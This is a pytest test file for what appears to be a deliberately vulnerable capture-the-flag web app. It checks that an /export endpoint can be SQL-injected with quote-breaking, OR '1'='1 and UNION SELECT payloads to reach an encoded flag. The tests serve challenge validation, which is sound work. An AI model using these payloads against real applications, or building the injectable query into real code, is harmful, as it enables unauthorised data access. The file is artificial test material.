"""Tests for Phase 4 second SQL injection on /export and encoded payload retrieval."""
import base64
import sqlite3
import pytest


def test_export_authentication(client, auth):
    """Test that /export requires authentication."""
    # Unauthenticated access must redirect to login
    unauth_resp1 = client.get('/export', follow_redirects=False)
    assert unauth_resp1.status_code == 302
    assert '/login' in unauth_resp1.headers['Location']

    unauth_resp2 = client.get('/export?reference=ARC-7F19', follow_redirects=False)
    assert unauth_resp2.status_code == 302
    assert '/login' in unauth_resp2.headers['Location']

    # Authenticated access succeeds
    auth.login('archivist', 'archive2026')
    auth_resp = client.get('/export')
    assert auth_resp.status_code == 200
    assert b"EXPORT MANIFEST VIEWER" in auth_resp.data


def test_valid_export_reference(client, auth):
    """Test querying valid export reference returns export data and encoded payload."""
    auth.login('archivist', 'archive2026')

    # Query ARC-7F19
    resp = client.get('/export?reference=ARC-7F19')
    assert resp.status_code == 200
    assert b"ARC-7F19" in resp.data
    assert b"DISPATCH_CONTAINER_VERIFIED" in resp.data
    assert b"W0NMQVNTSUZJRUQg" in resp.data

    # Query another valid operational reference
    resp2 = client.get('/export?reference=ARC-1001')
    assert resp2.status_code == 200
    assert b"ARC-1001" in resp2.data


def test_invalid_export_reference(client, auth):
    """Test querying non-existent export reference returns 'No export found'."""
    auth.login('archivist', 'archive2026')

    resp = client.get('/export?reference=ARC-NONEXISTENT')
    assert resp.status_code == 200
    assert b"No export found" in resp.data


def test_malformed_export_reference(client, auth):
    """Test that malformed input produces a realistic database error and not custom disclosure."""
    auth.login('archivist', 'archive2026')

    # Single quote in quoted equality context causes SQLite error
    resp = client.get("/export?reference='")
    assert resp.status_code == 200
    assert b"sqlite3.OperationalError" in resp.data or b"unrecognized token" in resp.data
    assert b"SQL injection detected" not in resp.data


def test_second_sqli_behavior(client, auth):
    """Test the second SQL injection vulnerability in quoted equality context: WHERE reference = 'INPUT'."""
    auth.login('archivist', 'archive2026')

    # Quoted equality bypass: ' OR '1'='1
    resp_or = client.get("/export?reference=' OR '1'='1")
    assert resp_or.status_code == 200
    assert b"DISPATCH_CONTAINER_VERIFIED" in resp_or.data
    assert b"No export found" not in resp_or.data
    assert b"sqlite3.OperationalError" not in resp_or.data

    # Targeted equality injection: ' OR reference = 'ARC-7F19' --
    resp_target = client.get("/export?reference=' OR reference='ARC-7F19' --")
    assert resp_target.status_code == 200
    assert b"ARC-7F19" in resp_target.data
    assert b"W0NMQVNTSUZJRUQg" in resp_target.data

    # 4-column UNION injection in /export (different from 3 columns in /control)
    union_payload = "' UNION SELECT 999, 'INJECTED_REF_99', 'INJECTED_PAYLOAD_DATA', '2026-01-01' --"
    resp_union = client.get(f"/export?reference={union_payload}")
    assert resp_union.status_code == 200
    assert b"INJECTED_REF_99" in resp_union.data
    assert b"INJECTED_PAYLOAD_DATA" in resp_union.data


def test_encoded_payload_presence(client, auth):
    """Test that the retrieved payload is encoded and reveals the incident flag only upon decoding."""
    auth.login('archivist', 'archive2026')

    resp = client.get('/export?reference=ARC-7F19')
    assert resp.status_code == 200

    # Ensure unencoded flag does NOT appear in the HTTP response HTML directly
    assert b"flag{" not in resp.data.lower()
    assert b"owasp{" not in resp.data.lower()

    # Extract the Base64 payload from HTML
    html_text = resp.data.decode('utf-8')
    assert 'W0NMQVNTSUZJRUQg' in html_text

    import re
    match = re.search(r'<textarea[^>]*id="payload-box"[^>]*>(.*?)</textarea>', html_text, re.DOTALL)
    assert match is not None, "Could not find payload-box textarea in response"
    textarea_content = match.group(1).strip()

    # Decode Base64 payload
    decoded_bytes = base64.b64decode(textarea_content)
    decoded_text = decoded_bytes.decode('utf-8')

    # Verify incident report metadata and embedded flag in decoded payload
    assert "INCIDENT ID: REC-0909" in decoded_text
    assert "ARC-7F19" in decoded_text
    assert "INCIDENT RECOVERY FLAG:" in decoded_text
    assert re.search(r'(?:flag|owasp)\{[a-z0-9_]+\}', decoded_text, re.IGNORECASE) is not None


def test_anti_shortcuts_and_no_flag_column(client, auth, app):
    """Test anti-shortcuts: no direct flag endpoints, parameters, or flag column in exports."""
    auth.login('archivist', 'archive2026')

    # Anti-shortcut routes
    assert client.get('/flag').status_code == 404
    assert client.get('/api/flag').status_code == 404
    assert client.get('/admin/debug').status_code == 404
    assert client.get('/debug').status_code == 404

    # Anti-shortcut parameter on /export
    resp_param = client.get('/export?flag=true')
    assert resp_param.status_code == 200
    assert b"flag{" not in resp_param.data.lower()
    assert b"owasp{" not in resp_param.data.lower()

    # Verify no flag column in exports table schema
    with app.app_context():
        from app.database import get_db
        db = get_db()
        cols = [col[1].lower() for col in db.execute("PRAGMA table_info(exports)").fetchall()]
        assert 'flag' not in cols
